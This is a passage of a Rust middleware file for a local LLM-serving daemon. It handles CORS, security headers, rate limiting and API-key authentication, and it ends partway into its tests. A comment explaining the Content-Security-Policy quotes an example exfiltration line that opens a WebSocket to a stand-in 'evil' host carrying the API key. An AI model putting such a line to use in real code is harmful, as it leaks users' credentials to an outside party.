use std::net::IpAddr;
use std::sync::Arc;
use std::time::Instant;

use axum::extract::{ConnectInfo, Request, State};
use axum::http::{HeaderValue, Method, StatusCode};
use axum::middleware::Next;
use axum::response::{IntoResponse, Response};
use axum::Json;
use dashmap::DashMap;
use tower_http::cors::CorsLayer;

use crate::api::server::AppState;

/// Constant-time byte comparison to prevent timing side-channel attacks on API key validation.
/// Iterates over max(len) bytes to avoid leaking the expected token length via timing.
fn constant_time_eq(a: &[u8], b: &[u8]) -> bool {
    let mut diff = (a.len() != b.len()) as u8;
    let max_len = a.len().max(b.len());
    for i in 0..max_len {
        let ab = a.get(i).copied().unwrap_or(0);
        let bb = b.get(i).copied().unwrap_or(0);
        diff |= ab ^ bb;
    }
    diff == 0
}

/// Create a CORS layer restricted to localhost origins on the configured port.
///
/// Dynamically builds the origin whitelist from the actual listen port so users
/// running on non-default ports (e.g. `-p 9000`) don't get blocked by CORS.
pub fn cors_layer(port: u16) -> CorsLayer {
    let mut origins: Vec<HeaderValue> = Vec::with_capacity(3);
    if let Ok(v) = format!("http://localhost:{port}").parse::<HeaderValue>() {
        origins.push(v);
    }
    if let Ok(v) = format!("http://127.0.0.1:{port}").parse::<HeaderValue>() {
        origins.push(v);
    }
    // IPv6 loopback — browsers on IPv6-only stacks resolve `localhost` to
    // `[::1]` and send `Origin: http://[::1]:port`, which the v4 entries miss.
    if let Ok(v) = format!("http://[::1]:{port}").parse::<HeaderValue>() {
        origins.push(v);
    }
    CorsLayer::new()
        .allow_origin(origins)
        .allow_methods([
            Method::GET,
            Method::POST,
            Method::PUT,
            Method::DELETE,
            Method::OPTIONS,
        ])
        .allow_headers([
            axum::http::header::CONTENT_TYPE,
            axum::http::header::AUTHORIZATION,
            axum::http::header::ACCEPT,
            axum::http::HeaderName::from_static("x-api-key"),
            axum::http::HeaderName::from_static("anthropic-version"),
            // R108: SDKs send `anthropic-beta` to opt into preview features
            // (extended thinking, token-efficient tools, etc.). The header
            // is captured at `anthropic/mod.rs::proxy_beta` and forwarded
            // upstream — without listing it here, browser preflight strips
            // it on cross-origin requests, silently degrading to vanilla
            // Claude behavior.
            axum::http::HeaderName::from_static("anthropic-beta"),
        ])
}

/// An answer that runs no model and takes this long is named in the log.
const SLOW_ANSWER_MS: u64 = 1_000;
/// At most one slow-answer line this often; the others are counted into it.
const SLOW_ANSWER_LOG_GAP_MS: u64 = 10_000;

/// Which slow answers are written to the log, so a machine that has started
/// swapping — when EVERY answer is slow — writes one line every ten seconds
/// with a count, not one per poll of every dashboard panel.
pub(crate) struct SlowAnswerLog {
    last_written_ms: std::sync::atomic::AtomicU64,
    unwritten: std::sync::atomic::AtomicU64,
}

impl SlowAnswerLog {
    pub(crate) const fn new() -> Self {
        Self {
            last_written_ms: std::sync::atomic::AtomicU64::new(0),
            unwritten: std::sync::atomic::AtomicU64::new(0),
        }
    }

    /// The line for an answer that took `took_ms`, or `None` when it was quick
    /// or a line was written less than `SLOW_ANSWER_LOG_GAP_MS` ago (then it
    /// is counted into the next line). `now_ms` is any monotonic clock.
    pub(crate) fn line(
        &self,
        method: &Method,
        path: &str,
        status: StatusCode,
        took_ms: u64,
        now_ms: u64,
    ) -> Option<String> {
        use std::sync::atomic::Ordering;
        if took_ms < SLOW_ANSWER_MS {
            return None;
        }
        let last = self.last_written_ms.load(Ordering::Relaxed);
        let due = last == 0 || now_ms.saturating_sub(last) >= SLOW_ANSWER_LOG_GAP_MS;
        if !due
            || self
                .last_written_ms
                .compare_exchange(last, now_ms.max(1), Ordering::Relaxed, Ordering::Relaxed)
                .is_err()
        {
            self.unwritten.fetch_add(1, Ordering::Relaxed);
            return None;
        }
        let also = match self.unwritten.swap(0, Ordering::Relaxed) {
            0 => String::new(),
            n => format!(" ({n} more slow answers since the last line)"),
        };
        Some(format!(
            "slow answer: {method} {path} took {took_ms} ms, status {}{also}",
            status.as_u16()
        ))
    }
}

/// Names, in the log, an answer that runs no model and still took a second or
/// more — layered only over the routes that do not generate (`server.rs`),
/// where a reply is slow by nature.
///
/// A tester's dashboard saw one call in five to `/api/admin/models` take 2.8 s
/// against a 0.03 s median (field report, 2026-12-12), on a computer with
/// little memory free; 25 of 25 calls here took 21 ms, and nothing in the
/// node's log could say which answer had stalled, or when. Prior art:
/// PostgreSQL's `log_min_duration_statement` and MySQL's slow query log — a
/// tail that cannot be reproduced on demand is found by having each instance
/// of it write itself down, with the path only (a query string can carry a
/// ticket).
pub async fn log_slow_answers(req: Request, next: Next) -> Response {
    static LOG: SlowAnswerLog = SlowAnswerLog::new();
    static CLOCK: std::sync::OnceLock<Instant> = std::sync::OnceLock::new();
    let started = Instant::now();
    let method = req.method().clone();
    let uri = req.uri().clone();
    let response = next.run(req).await;
    let took_ms = started.elapsed().as_millis() as u64;
    let now_ms = CLOCK.get_or_init(Instant::now).elapsed().as_millis() as u64;
    if let Some(line) = LOG.line(&method, uri.path(), response.status(), took_ms, now_ms) {
        tracing::info!("{line}");
    }
    response
}

/// Security headers middleware — adds defensive headers to all responses.
pub async fn security_headers(req: Request, next: Next) -> Response {
    let mut response = next.run(req).await;
    let headers = response.headers_mut();
    headers.insert(
        axum::http::header::X_CONTENT_TYPE_OPTIONS,
        HeaderValue::from_static("nosniff"),
    );
    headers.insert(
        axum::http::header::X_FRAME_OPTIONS,
        HeaderValue::from_static("DENY"),
    );
    headers.insert(
        axum::http::header::REFERRER_POLICY,
        HeaderValue::from_static("no-referrer"),
    );
    // SEC: `connect-src 'self'` covers both same-origin XHR/fetch AND same-
    // origin WebSocket upgrades (CSP Level 3). The previous `ws: wss:` allowed
    // any host — making post-XSS exfiltration (e.g. `new WebSocket('ws://evil/'+key)`)
    // possible despite `script-src 'self'` blocking inline scripts. Same-origin
    // is the only place the dashboard ever needs to talk.
    headers.insert(
        axum::http::header::CONTENT_SECURITY_POLICY,
        HeaderValue::from_static(
            "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; connect-src 'self'; img-src 'self' data: blob:; font-src 'self'; frame-ancestors 'none'; base-uri 'self'; form-action 'self'",
        ),
    );
    response
}

/// Bucket category for rate limiting — each category has its own token bucket per IP.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
enum BucketKind {
    Api,
    Admin,
    /// Stricter rate limit for sensitive key-management endpoints.
    SensitiveAdmin,
    /// Provider health polling. Makes external calls like the probes, so it is
    /// still capped — but in its own bucket, sized to the cadence the dashboard
    /// actually polls at (30s by default, i.e. 2/min). Sharing the probe bucket
    /// meant the dashboard's own default polling plus ordinary interaction
    /// exceeded the limit and the page 429'd itself.
    /// Cloud-model availability probes. Makes external API calls, so it stays
    /// capped — but in its own bucket, because it is fired AUTOMATICALLY by the
    /// dashboard rather than by a person doing something sensitive.
    ProviderModelStatus,
    /// WebSocket ticket issuance. Bounded for its own reason — every ticket
    /// writes an entry to `state.events.ws_tickets` — which is unrelated to the
    /// external-API cost that sets `SENSITIVE_ADMIN_RPM`. Sharing one bucket
    /// meant a normal dashboard load, which issues a ticket and probes provider
    /// status at the same time, exhausted the budget between them and had its
    /// WebSocket refused; live updates then stop for the whole page.
    WsTicket,
}

/// Requests per minute for sensitive key-management endpoints.
const SENSITIVE_ADMIN_RPM: u64 = 5;
/// Requests per minute for cloud-model availability probes.
///
/// Sized by the same argument as `PROVIDER_HEALTH_RPM`, and for the same reason
/// it was raised from 6: **budgets are keyed by client IP, not by browser tab**,
/// so one machine with several dashboards open shares this. The frontend already
/// batches up to 20 models per call and caches each result for 60s, so a tab
/// costs about one request a minute — which made the previous shared value of 5
/// mean "five tabs", after which model badges silently stopped updating
/// (`if (!resp.ok) return;` in notifications.js swallows the 429).
///
/// It sat in `SensitiveAdmin` alongside key and provider MUTATIONS plus the
/// update endpoints, which genuinely want a tight cap because a person triggers
/// them deliberately. This one the dashboard fires by itself, so sharing that
/// budget put automatic traffic on a human-scale limit — the same mistake the
/// ws-ticket bucket was split out to fix.
const PROVIDER_MODEL_STATUS_RPM: u64 = 20;
/// Requests per minute for WebSocket ticket issuance. Generous enough for a
/// dashboard that reconnects a few times (each reconnect needs a fresh ticket),
/// tight enough that a token holder cannot flood the ticket map.
const WS_TICKET_RPM: u64 = 30;
/// Maximum rate-limiter buckets to prevent memory exhaustion from IP spoofing.
const MAX_RATE_BUCKETS: usize = 50_000;

/// Token-bucket rate limiter keyed by client IP address.
///
/// Each IP gets separate buckets for API and admin endpoints that refill
/// at their respective `rpm` rates per minute.
#[derive(Clone)]
pub struct RateLimiter {
    /// Map from (IP, bucket_kind) → (tokens_remaining, last_refill_time)
    buckets: Arc<DashMap<(IpAddr, BucketKind), (u64, Instant)>>,
    /// Per-IP throttle for the rejection WARN: (last logged, suppressed since).
    ///
    /// A rejected client that retries in a loop otherwise emits one WARN per
    /// request, indefinitely. Measured 2026-08-07: a single dashboard tab
    /// holding a stale API key produced **1046 rate-limit warnings in 23
    /// minutes**, 96% of all warnings on the node, which is exactly how a real
    /// problem gets buried (cf. the departed-peer log flood, gotcha #220).
    /// Bounded by the same IP cap and swept by the same `cleanup`.
    rejection_log: Arc<DashMap<IpAddr, (Option<Instant>, u64)>>,
    /// Requests per minute for normal endpoints (`/v1/`, `/api/chat`)
    pub rpm: u64,
    /// Whether [`Self::rpm`] also holds the programs on this computer: only
    /// where the owner set it ([`Self::from_config`]).
    pub holds_this_computer: bool,
    /// Requests per minute for admin endpoints (`/api/admin/`)
    pub admin_rpm: u64,
}

impl RateLimiter {
    /// Create a new rate limiter with the given limits.
    pub fn new(rpm: u64, admin_rpm: u64) -> Self {
        Self {
            buckets: Arc::new(DashMap::new()),
            rejection_log: Arc::new(DashMap::new()),
            rpm,
            admin_rpm,
            holds_this_computer: true,
        }
    }

    /// The limits the owner set, and what an unset one means.
    ///
    /// Unset, `rate_limit_rpm` leaves the programs on THIS computer unlimited:
    /// it was 60 a minute for everyone until 2026-12-24, and one agent on a
    /// quick model passes that by itself (Qwen3.5-4B: 20 calls in 19 s), then
    /// waited out the minute `retry-after` told it to. Ollama, llama.cpp's
    /// server and vLLM limit nobody. Another computer keeps a bound a loop
    /// hits and an agent does not.
    pub fn from_config(api: &crate::config::ApiConfig) -> Self {
        const OTHERS_RPM: u64 = 600;
        const ADMIN_RPM: u64 = 200;
        Self {
            holds_this_computer: api.rate_limit_rpm.is_some(),
            ..Self::new(
                api.rate_limit_rpm.unwrap_or(OTHERS_RPM),
                api.rate_limit_admin_rpm.unwrap_or(ADMIN_RPM),
            )
        }
    }

    /// Remove entries that have been idle longer than the given window.
    /// Call this periodically (e.g. every few minutes) to prevent unbounded growth
    /// from unique client IPs accumulating over time.
    pub fn cleanup(&self, max_idle: std::time::Duration) {
        let now = Instant::now();
        self.buckets
            .retain(|_key, (_, last_refill)| now.duration_since(*last_refill) < max_idle);
        self.rejection_log
            .retain(|_ip, (last, _)| last.is_some_and(|t| now.duration_since(t) < max_idle));
    }

    /// Whether this rejection should be logged, and how many were suppressed
    /// since the last one that was. Returns `None` to stay quiet.
    ///
    /// See [`Self::rejection_log`] for why this exists.
    fn take_rejection_log(&self, ip: IpAddr) -> Option<u64> {
        const LOG_EVERY: std::time::Duration = std::time::Duration::from_secs(60);
        let now = Instant::now();
        // Same len()-before-entry() ordering as `try_acquire`, and for the same
        // deadlock reason. At capacity, log rather than go silent: a flood is
        // then exactly what an operator needs to see.
        if !self.rejection_log.contains_key(&ip) && self.rejection_log.len() >= MAX_RATE_BUCKETS {
            return Some(0);
        }
        let mut entry = self.rejection_log.entry(ip).or_insert((None, 0));
        let (last, suppressed) = *entry;
        match last {
            Some(t) if now.duration_since(t) < LOG_EVERY => {
                *entry = (last, suppressed.saturating_add(1));
                None
            }
            _ => {
                *entry = (Some(now), 0);
                Some(suppressed)
            }
        }
    }

    /// The bucket a request draws on and its limit, `None` where there is none
    /// (health, static files, the page itself).
    fn budget(&self, path: &str, is_mutating: bool) -> Option<(BucketKind, u64)> {
        // Sensitive endpoints: external-API probes always restricted; key/provider
        // mutations restricted but reads use the normal admin bucket (page loads
        // call these on every refresh and hitting 5/min breaks the dashboard).
        // `/api/admin/provider-health` deliberately has NO dedicated bucket.
        //
        // It used to, to bound how fast we could be made to call out to cloud
        // providers — each request probed every configured provider with a
        // billable call. `provider_health` now caches its result for 30s, so
        // the outbound cost is bounded by that TTL no matter how often the
        // endpoint is hit, and the request itself is a cheap cached read like
        // any other dashboard GET.
        //
        // Keeping the old 20/min then throttled only the cheap part: budgets
        // are per-IP, several dashboard tabs share one, and a node was logging
        // ~800 refusals an hour for reads that cost nothing — while the badge
        // those tabs draw went stale. Falls through to the normal admin bucket.
        let budget = if path == "/api/admin/provider-model-status" {
            (BucketKind::ProviderModelStatus, PROVIDER_MODEL_STATUS_RPM)
        } else if ((path == "/api/admin/providers" || path == "/api/admin/api-key") && is_mutating)
            // Auto-update endpoints: download + SHA256 verify + atomic
            // rename. Strict cap so a runaway caller can't trigger
            // repeated update downloads (each is a heavy GitHub fetch).
            || path == "/api/admin/update/check"
            || path == "/api/admin/update/apply"
        {
            (BucketKind::SensitiveAdmin, SENSITIVE_ADMIN_RPM)
        } else if path == "/api/admin/ws-ticket" {
            // SEC: each issuance writes a fresh entry to
            // `state.events.ws_tickets`, so this stays bounded — but in its own
            // bucket, not shared with the external-API probes.
            (BucketKind::WsTicket, WS_TICKET_RPM)
        } else if path.starts_with("/api/admin/") || path.starts_with("/api/claude-code/") {
            (BucketKind::Admin, self.admin_rpm)
        } else if path.starts_with("/v1/") || path.starts_with("/api/chat") || path == "/mcp" {
            (BucketKind::Api, self.rpm)
        } else {
            return None;
        };
        Some(budget)
    }

    /// Takes a request off its budget, or says how many seconds to wait for the
    /// next and why. `is_this_machine` is `RequestOrigin`'s answer.
    fn refusal(
        &self,
        ip: IpAddr,
        is_this_machine: bool,
        path: &str,
        is_mutating: bool,
    ) -> Option<(u64, String)> {
        let (kind, limit) = self.budget(path, is_mutating)?;
        let for_models = kind == BucketKind::Api;
        if for_models && is_this_machine && !self.holds_this_computer {
            return None;
        }
        if self.try_acquire(ip, path, is_mutating) {
            return None;
        }
        // Until the bucket holds one more, not the minute it is counted over: an
        // SDK sleeps for as long as `retry-after` says.
        let wait = 60u64.div_ceil(limit.max(1));
        let message = if for_models {
            format!(
                "Rate limit exceeded: {limit} requests a minute from one computer. \
                 `rate_limit_rpm` under `[api]` in config.toml changes it."
            )
        } else {
            "Rate limit exceeded. Please slow down.".to_string()
        };
        Some((wait, message))
    }

    /// Try to consume one token for the given IP, path, and HTTP method.
    /// Returns `true` if allowed, `false` if rate-limited.
    fn try_acquire(&self, ip: IpAddr, path: &str, is_mutating: bool) -> bool {
        let Some((kind, limit)) = self.budget(path, is_mutating) else {
            return true;
        };

        let now = Instant::now();
        let key = (ip, kind);

        // Cap total tracked buckets to prevent memory exhaustion from IP spoofing.
        // Check len() BEFORE entry() to avoid deadlock — DashMap::len() reads all
        // shards, but entry() holds a write lock on one shard. Calling len() while
        // holding an entry write lock deadlocks when len() tries to read the same shard.
        if !self.buckets.contains_key(&key) && self.buckets.len() >= MAX_RATE_BUCKETS {
            tracing::warn!(
                capacity = MAX_RATE_BUCKETS,
                "Rate limiter at capacity — denying new client"
            );
            return false;
        }

        let mut entry = match self.buckets.entry(key) {
            dashmap::mapref::entry::Entry::Occupied(e) => e.into_ref(),
            dashmap::mapref::entry::Entry::Vacant(v) => v.insert((limit, now)),
        };
        let (ref mut tokens, ref mut last_refill) = *entry;

        // Refill tokens based on elapsed time
        let elapsed = now.duration_since(*last_refill);
        let refill = (elapsed.as_secs_f64() / 60.0 * limit as f64) as u64;
        if refill > 0 {
            *tokens = (*tokens + refill).min(limit);
            *last_refill = now;
        }

        if *tokens > 0 {
            *tokens -= 1;
            true
        } else {
            false
        }
    }
}

/// Whether `path` is an admin GET that proxies to an external service
/// (HuggingFace, configured cloud providers). These paths stay
/// rate-limited even from loopback so a runaway local script — or a
/// malicious browser extension running on localhost:8800 — can't loop-
/// call them and burn HuggingFace / cloud-provider API quota or get our
/// IP banned.
///
/// Use prefix matching for `/api/admin/hf/source/*` — the model_id path
/// param means the canonical path varies per request and exact-match
/// would miss everything.
fn is_outbound_admin_path(path: &str) -> bool {
    path == "/api/admin/hf/probe"
        || path == "/api/admin/hf/search"
        || path == "/api/admin/provider-health"
        || path.starts_with("/api/admin/hf/source/")
}

/// Rate-limiting middleware.
///
/// Returns HTTP 429 Too Many Requests when a client exceeds their per-minute
/// request budget. Limits are configured via `rate_limit_rpm` (for `/v1/` and
/// `/api/chat` endpoints) and `rate_limit_admin_rpm` (for `/api/admin/`).
pub async fn rate_limit_middleware(
    ConnectInfo(addr): ConnectInfo<std::net::SocketAddr>,
    State(state): State<AppState>,
    req: Request,
    next: Next,
) -> Response {
    let path = req.uri().path().to_string();
    let is_mutating = !matches!(
        req.method(),
        &axum::http::Method::GET | &axum::http::Method::HEAD | &axum::http::Method::OPTIONS
    );
    let limiter = &state.rate_limiter;

    // Exempt localhost admin GET requests from rate limiting — the dashboard
    // polls these frequently and rate limiting causes a feedback loop
    // (429 → error banner → reconnect → more requests → more 429s).
    //
    // BUT carve out endpoints that proxy to external services (HF probe /
    // search) so a runaway local script — or a malicious browser extension
    // running on localhost:8800 — can't loop-call them and burn HuggingFace
    // API quota or get our IP banned.
    // "At this machine", not "over loopback": a same-host reverse proxy is
    // loopback for every visitor (`api::origin`).
    let is_this_machine =
        crate::api::origin::RequestOrigin::new(addr.ip(), req.headers()).is_this_machine();
    let is_admin_get = path.starts_with("/api/admin/") && !is_mutating;
    if is_this_machine && is_admin_get && !is_outbound_admin_path(&path) {
        return next.run(req).await;
    }

    if let Some((wait, message)) = limiter.refusal(addr.ip(), is_this_machine, &path, is_mutating) {
        if let Some(suppressed) = limiter.take_rejection_log(addr.ip()) {
            tracing::warn!(
                ip = %addr.ip(),
                path = %path,
                suppressed_since_last = suppressed,
                "Rate limit exceeded"
            );
        }
        let body = serde_json::json!({
            "error": {
                "message": message,
                "type": "rate_limit_error",
                "param": null,
                "code": "rate_limit_error"
            }
        });
        return Response::builder()
            .status(StatusCode::TOO_MANY_REQUESTS)
            .header("content-type", "application/json")
            .header("retry-after", wait.to_string())
            .body(axum::body::Body::from(
                serde_json::to_string(&body).unwrap_or_default(),
            ))
            .unwrap_or_else(|_| (StatusCode::TOO_MANY_REQUESTS, Json(body)).into_response());
    }

    next.run(req).await
}

/// Whether the request looks like a same-origin browser fetch — used to
/// gate the loopback exemption on `GET /api/admin/api-key` so a
/// non-browser local process (curl, python) can't grab the API key.
///
/// Two acceptable signals:
///   * `Origin` matches this daemon's own origin (browsers send this on
///     CORS-relevant requests — POST, DELETE, cross-origin GET).
///   * `Sec-Fetch-Site: same-origin` (modern browsers auto-send this
///     for every same-origin request; curl/python don't send it).
///
/// Validate the per-page bootstrap nonce on a `GET /api/admin/api-key`
/// request. The dashboard handler in `api/server.rs::serve_dashboard_with_nonce`
/// substitutes a freshly-issued single-use nonce into the served HTML;
/// the dashboard JS (`frontend/js/components/settings.js::loadApiKey`)
/// reads it from `<meta name="bootstrap-nonce">` and sends it as the
/// `X-Dashboard-Nonce` header on its bootstrap fetch. The check is one-
/// time-use AND TTL-bounded (60s).
///
/// This replaces the prior `Sec-Fetch-Site: same-origin` fallback (a
/// curl-spoofable header). A loopback attacker who lacks ability to read
/// the served HTML now needs to either guess a 32-byte random value
/// (infeasible) or actively race the legitimate dashboard's bootstrap
/// fetch (a much narrower window that requires precisely-timed local
/// activity).
fn is_valid_bootstrap_nonce(state: &AppState, headers: &axum::http::HeaderMap) -> bool {
    let Some(nonce) = headers
        .get("x-dashboard-nonce")
        .and_then(|v| v.to_str().ok())
    else {
        return false;
    };
    // Length-bound the input before consulting the DashMap so a malicious
    // caller can't grind cycles by sending megabyte-long strings.
    if nonce.len() > 64 {
        return false;
    }
    state.consume_bootstrap_nonce(nonce)
}

/// Check whether a request is exempt from Bearer token authentication.
///
/// Frontend routes, health checks, and static assets are always exempt.
/// Dashboard data endpoints are only exempt from localhost (the local browser).
/// Remote clients must always authenticate with the Bearer token.
fn is_exempt_request(path: &str, method: &Method, is_loopback: bool) -> bool {
    // Frontend routes, health checks, static assets — always exempt (any origin)
    if matches!(
        path,
        "/" | "/health" | "/health/ready" | "/admin" | "/chat" | "/setup" | "/favicon.ico"
    ) || path.starts_with("/static/")
        || path.starts_with("/admin/")
        || path.starts_with("/chat/")
    {
        return true;
    }

    // /metrics is exempt but only from localhost to prevent remote recon.
    // R138 (closes R101/R102 deferrals): the `api.metrics_auth_required`
    // config flag can tighten this further by REMOVING the loopback
    // exemption — see `auth_middleware`, which short-circuits to the
    // non-exempt branch when the flag is set. We keep this helper itself
    // pure (no AppState) so the test matrix stays simple.
    if path == "/metrics" && is_loopback {
        return true;
    }

    // /api/admin/ws is Bearer-exempt because WebSocket upgrades can't carry
    // an Authorization header from a browser. The handler (api/websocket.rs)
    // instead validates a single-use short-lived ticket obtained via
    // `POST /api/admin/ws-ticket` — that endpoint IS Bearer-authed via this
    // same middleware. Without a valid ticket the handler returns 401
    // regardless of origin, so exposing the upgrade path here is safe.
    if path == "/api/admin/ws" && *method == Method::GET {
        return true;
    }

    // Historical note: read-only admin GET endpoints used to be exempt from
    // Bearer auth on loopback. The exemption was removed — any local process
    // (malicious browser extension, rogue service) could otherwise scrape
    // live peer / model / network data without credentials. The dashboard
    // already authenticates every call through `App.authFetch` in
    // frontend/js/core/data.js, so removing the exemption is transparent
    // to it. CLI / remote clients were already required to authenticate.
    let _ = (method, is_loopback); // silence unused-arg warnings in this arm
    false
}

/// Bearer token authentication middleware.
///
/// Checks the `Authorization: Bearer <token>` header against the stored API key.
/// Exempt paths (frontend routes, health, static assets, WebSocket upgrades) are
/// passed through without authentication.
pub async fn auth_middleware(
    ConnectInfo(addr): ConnectInfo<std::net::SocketAddr>,
    State(state): State<AppState>,
    req: Request,
    next: Next,
) -> Response {
    let path = req.uri().path().to_string();
    let method = req.method().clone();
    // Decided once, from the socket AND the headers — see `api::origin`. Every
    // "only for the person at this machine" branch below reads this, never
    // `addr.ip().is_loopback()`, which a same-host reverse proxy satisfies on
    // behalf of anyone who can reach it.
    let origin = crate::api::origin::RequestOrigin::new(addr.ip(), req.headers());

    // R138 (closes R101/R102 deferrals about /metrics credit-balance
    // disclosure): when `api.metrics_auth_required` is set, /metrics
    // is NOT exempt even on loopback — Prometheus scrapers must send
    // a Bearer token. Default false preserves the existing convention
    // (and the dashboard's loopback scrape). Read LIVE: a user who turns it
    // on has decided the figures are not for everyone on this machine, and
    // that holds from the save (reference.md says so).
    if state.shared_state.cfg().api.metrics_auth_required && path == "/metrics" {
        // Skip the loopback-exempt branch — fall through to Bearer check.
    } else if is_exempt_request(&path, &method, origin.is_this_machine()) {
        // Exempt frontend routes, health, read-only dashboard endpoints (loopback-gated)
        return next.run(req).await;
    }

    // Exempt API key retrieval on first dashboard load. Two independent
    // conditions, and BOTH are required:
    //
    //   1. The request arrived over a network the operator has vouched for —
    //      see `api::dashboard_trust`. This used to be a bare
    //      `addr.ip().is_loopback()`, which is not the question we mean: a
    //      same-host reverse proxy satisfies it on behalf of a remote client,
    //      while a container publish or a Tailscale subnet router never
    //      satisfies it even for the operator sitting at the host.
    //   2. The request carries a valid one-time-use bootstrap nonce that the
    //      dashboard handler embedded in the served HTML for this page load.
    //      See `is_valid_bootstrap_nonce` — the prior `Sec-Fetch-Site`
    //      fallback was curl-spoofable, so any local process could read the
    //      api-key by setting that header.
    //
    // The dashboard JS reads the nonce out of `<meta name="bootstrap-nonce">`
    // and sends it as `X-Dashboard-Nonce`.
    //
    // Be clear about what (2) is and is not worth. It defends against a
    // NON-BROWSER process that cannot read the served HTML — the `curl` that
    // used to spoof `Sec-Fetch-Site`. It is NOT a barrier against anyone who
    // can reach this port: `/admin` is unauthenticated, so scraping a fresh
    // nonce and spending it is two ordinary requests (verified). Nor is it a
    // barrier locally — the api_key file in data_dir is mode 0o600, and any
    // same-UID process with shell access already has the key.
    //
    // So the real boundary is (1), and "trusted network" must be read
    // literally: on a network this node trusts, anything that can open a TCP
    // connection to the API port can obtain the API key, and with it admin
    // and inference. That is the intended bargain for a tailnet — an
    // authenticated set of devices the operator chose — which is why LAN is
    // opt-in and `api.dashboard_trust_overlay` exists to decline even that.
    if path == "/api/admin/api-key"
        && method == Method::GET
        && crate::api::dashboard_trust::classify(&state.shared_state, origin)
            .await
            .is_trusted()
        && is_valid_bootstrap_nonce(&state, req.headers())
    {
        return next.run(req).await;
    }
    // Otherwise fall through — the handler will fail auth normally with 401.

    // WebSocket upgrades at /api/admin/ws: no Bearer exemption.
    // Browsers can't set an Authorization header on WebSocket upgrades, so
    // the WS handler itself validates a short-lived single-use ticket from
    // `POST /api/admin/ws-ticket` (Bearer-authed) passed as `?t=<hex>`.
    // See api/websocket.rs::handler and api/websocket.rs::issue_ticket.

    // Exempt internal forwarded requests authenticated with per-process secret token.
    // Only from this machine — this is for local inter-process communication only.
    if origin.is_this_machine() {
        if let Some(token) = req
            .headers()
            .get("x-swarm-internal-token")
            .and_then(|v| v.to_str().ok())
        {
            if constant_time_eq(
                token.as_bytes(),
                state.shared_state.internal_auth_token.as_bytes(),
            ) {
                return next.run(req).await;
            }
        }
    }

    // Exempt peer-forwarded inference requests.
    // Only scoped to inference paths (/v1/chat/completions, /v1/messages) to prevent
    // known peers from bypassing auth on admin/management endpoints.
    if req.headers().get("x-swarm-forwarded").is_some() {
        let is_inference_path =
            path.starts_with("/v1/chat/completions") || path.starts_with("/v1/messages");

        if origin.is_this_machine() {
            // Loopback requires internal token (prevents localhost bypass)
            if let Some(token) = req
                .headers()
                .get("x-swarm-internal-token")
                .and_then(|v| v.to_str().ok())
            {
                if is_inference_path
                    && constant_time_eq(
                        token.as_bytes(),
                        state.shared_state.internal_auth_token.as_bytes(),
                    )
                {
                    return next.run(req).await;
                }
            }
            // Loopback without valid token: fall through to normal Bearer auth.
        }
        // Non-loopback peer-forwarded inference requests authenticate via the
        // shared cluster Bearer (forward_to_peer forwards Authorization:
        // Bearer verbatim — see gotcha #30). internal_auth_token is per-process
        // random and never crosses node boundaries, so the previous "known
        // peer IP + internal token" gate here was unreachable dead code.
        // Falling through to the normal Bearer check below is correct.
    }

    let expected_key = &state.shared_state.api_key;

    let extracted = super::extract_bearer_token(req.headers());
    let token: Option<&str> = if extracted.is_empty() {
        None
    } else {
        Some(extracted)
    };

    match token {
        Some(t) if constant_time_eq(t.as_bytes(), expected_key.as_bytes()) => next.run(req).await,
        _ => {
            tracing::debug!(
                request_path = %path,
                auth_present = token.is_some(),
                "DIAG: auth failure"
            );
            let body = serde_json::json!({
                "error": {
                    "message": "Invalid or missing API key. Provide a valid Bearer token in the Authorization header.",
                    "type": "authentication_error",
                    "param": null,
                    "code": "authentication_error"
                }
            });
            (StatusCode::UNAUTHORIZED, Json(body)).into_response()
        }
    }
}

#[cfg(test)]
mod tests {
    /// A quick answer writes nothing; the first slow one is named with its
    /// path, time and status; slow answers inside the gap are counted into
    /// the next line rather than each written (a swapping machine makes
    /// every answer slow).
    #[test]
    fn a_slow_answer_is_named_and_a_run_of_them_is_counted() {
        use axum::http::{Method, StatusCode};
        let log = super::SlowAnswerLog::new();
        let get = Method::GET;
        assert_eq!(
            log.line(&get, "/api/admin/models", StatusCode::OK, 30, 5),
            None
        );
        assert_eq!(
            log.line(&get, "/api/admin/models", StatusCode::OK, 2_803, 10)
                .as_deref(),
            Some("slow answer: GET /api/admin/models took 2803 ms, status 200")
        );
        assert_eq!(
            log.line(&get, "/api/status", StatusCode::OK, 1_500, 4_000),
            None
        );
        assert_eq!(
            log.line(&get, "/api/peers", StatusCode::OK, 1_200, 9_000),
            None
        );
        assert_eq!(
            log.line(
                &get,
                "/api/status",
                StatusCode::REQUEST_TIMEOUT,
                300_000,
                10_010
            )
            .as_deref(),
            Some(
                "slow answer: GET /api/status took 300000 ms, status 408 \
                 (2 more slow answers since the last line)"
            )
        );
        // A clock that starts at 0 still writes its first line.
        let fresh = super::SlowAnswerLog::new();
        assert!(fresh.line(&get, "/", StatusCode::OK, 1_000, 0).is_some());
    }

    /// A client that keeps hitting the limit must not produce one warning per
    /// request. Regression for the 1046-warnings-in-23-minutes flood measured
    /// 2026-08-07.
    #[test]
    fn rejection_logging_is_throttled_per_ip() {
        let limiter = RateLimiter::new(60, 60);
        let ip: IpAddr = "127.0.0.1".parse().unwrap();
        // First rejection logs, and reports nothing suppressed yet.
        assert_eq!(limiter.take_rejection_log(ip), Some(0));
        // Everything inside the window stays quiet...
        for _ in 0..500 {
            assert_eq!(limiter.take_rejection_log(ip), None);
        }
        // ...but is counted, so the next line that does escape says how many.
        let entry = *limiter.rejection_log.get(&ip).unwrap();
        assert_eq!(
            entry.1, 500,
            "suppressed rejections must be counted, not dropped"
        );
        // A different client is throttled independently.
        let other: IpAddr = "10.0.0.7".parse().unwrap();
        assert_eq!(limiter.take_rejection_log(other), Some(0));
    }

    use super::*;

    #[test]
    fn outbound_admin_carve_out_catches_hf_probe_and_search() {
        // Loopback admin GET fast-path must NOT exempt these.
        assert!(is_outbound_admin_path("/api/admin/hf/probe"));
        assert!(is_outbound_admin_path("/api/admin/hf/search"));
        assert!(is_outbound_admin_path("/api/admin/provider-health"));
    }

    #[test]
    fn outbound_admin_carve_out_uses_prefix_for_hf_source() {
        // The canonical path varies per model_id (e.g.
        // /api/admin/hf/source/microsoft%2FPhi-3.5-mini). Prefix
        // matching catches every variant.
        assert!(is_outbound_admin_path("/api/admin/hf/source/abc"));
        assert!(is_outbound_admin_path(
            "/api/admin/hf/source/TinyLlama%2FTinyLlama-1.1B-Chat"
        ));
    }

    #[test]
